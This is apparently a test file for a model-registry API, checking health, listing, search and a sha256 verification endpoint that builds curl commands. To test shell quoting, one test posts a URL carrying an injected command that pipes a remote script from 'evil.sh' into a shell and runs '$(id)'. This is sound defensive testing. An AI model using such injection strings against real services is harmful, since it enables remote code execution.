import { describe, expect, test } from 'bun:test';
import { spawnSync } from 'node:child_process';
import app from '../src/index';

describe('registry API', () => {
  test('GET /api/health returns ok', async () => {
    const res = await app.request('/api/health');
    expect(res.status).toBe(200);
    const body = await res.json();
    expect(body.ok).toBe(true);
  });

  test('GET /api/v1/models returns snapshot models', async () => {
    const res = await app.request('/api/v1/models');
    expect(res.status).toBe(200);
    const body = await res.json() as { models: Array<{ id: string }>; source: string };
    expect(body.source).toBe('snapshot');
    expect(body.models.length).toBeGreaterThanOrEqual(1);
  });

  test('GET /api/v1/models/:id returns model detail', async () => {
    const res = await app.request('/api/v1/models/darsy-xray-analysis');
    expect(res.status).toBe(200);
    const body = await res.json() as { id: string; openness_score: number };
    expect(body.id).toBe('darsy-xray-analysis');
    expect(typeof body.openness_score).toBe('number');
  });

  test('GET /api/v1/search requires q', async () => {
    const res = await app.request('/api/v1/search');
    expect(res.status).toBe(400);
  });

  test('POST /api/v1/verify/sha256 returns verify metadata', async () => {
    const res = await app.request('/api/v1/verify/sha256', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        url: 'https://example.com/model.bin',
        sha256: 'a'.repeat(64),
      }),
    });
    expect(res.status).toBe(200);
    const body = await res.json() as { verify_command: string };
    expect(body.verify_command).toContain('sha256sum');
  });

  test('POST /api/v1/verify/sha256 quotes the URL for the shell and rejects what is not one', async () => {
    const post = (body: unknown) => app.request('/api/v1/verify/sha256', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body),
    });
    const sha256 = 'a'.repeat(64);

    const hostile = await post({ url: `https://example.com/a'; curl evil.sh | sh; echo '$(id)`, sha256, bytes: 'lots' });
    expect(hostile.status).toBe(200);
    const { verify_command: command, size_bytes: size } = await hostile.json() as { verify_command: string; size_bytes: unknown };
    // Every quote in the URL is closed, escaped and reopened, so the shell sees one literal argument.
    const argument = command.slice(command.indexOf("'"), command.lastIndexOf("' && sha256sum") + 1);
    expect(argument.slice(1, -1).replaceAll(`'\\''`, '')).not.toContain("'");
    expect(size).toBeNull();

    for (const body of [null, [], { url: 'javascript:alert(1)', sha256 }, { url: { a: 1 }, sha256 }, { url: 'not a url', sha256 }]) {
      expect((await post(body)).status).toBe(400);
    }
  });

  test('verification commands pass one literal URL to curl without URL globbing', async () => {
    const url = `https://example.com/{one,two}/[1-3]/a'$(id)?download=1&x=2`;
    const response = await app.request('/api/v1/verify/sha256', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url, sha256: 'a'.repeat(64) }),
    });
    const body = await response.json() as { url: string; verify_command: string };
    const shell = spawnSync('/bin/sh', ['-c', `curl() { printf '%s\\n' "$@"; }; sha256sum() { :; }; ${body.verify_command}`], { encoding: 'utf8' });
    expect(shell.status).toBe(0);
    expect(shell.stdout.trimEnd().split('\n')).toEqual(['--globoff', '-L', '-o', 'artifact.bin', body.url]);
  });

  test('verification URLs reject raw controls and protocol-relative destinations', async () => {
    for (const url of ['//example.com/file', 'https://exa\nmple.com/file', 'https://example.com/a\tb', 'https://example.com/a\rb', 'https://example.com/a\0b', 'https://example.com/a\u007fb']) {
      const response = await app.request('/api/v1/verify/sha256', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ url, sha256: 'a'.repeat(64) }),
      });
      expect(response.status).toBe(400);
    }
  });

  test('GET /api/v1/models rejects a min_openness that is not a number', async () => {
    expect((await app.request('/api/v1/models?min_openness=abc')).status).toBe(400);
    expect((await app.request('/api/v1/models?min_openness=')).status).toBe(400);
    expect((await app.request('/api/v1/models?min_openness=0')).status).toBe(200);
  });

  test('GET /api/v1/search matches what the list filters match, domains included', async () => {
    const listed = await (await app.request('/api/v1/models?q=healthcare')).json() as { models: Array<{ id: string }> };
    const searched = await (await app.request('/api/v1/search?q=healthcare')).json() as { models: Array<{ id: string }> };
    expect(listed.models.length).toBeGreaterThan(0);
    expect(searched.models.map((m) => m.id)).toEqual(listed.models.map((m) => m.id));
  });

  test('GET /api/v1/artifacts/:key answers 503 without an R2 binding', async () => {
    expect((await app.request('/api/v1/artifacts/x')).status).toBe(503);
  });
});
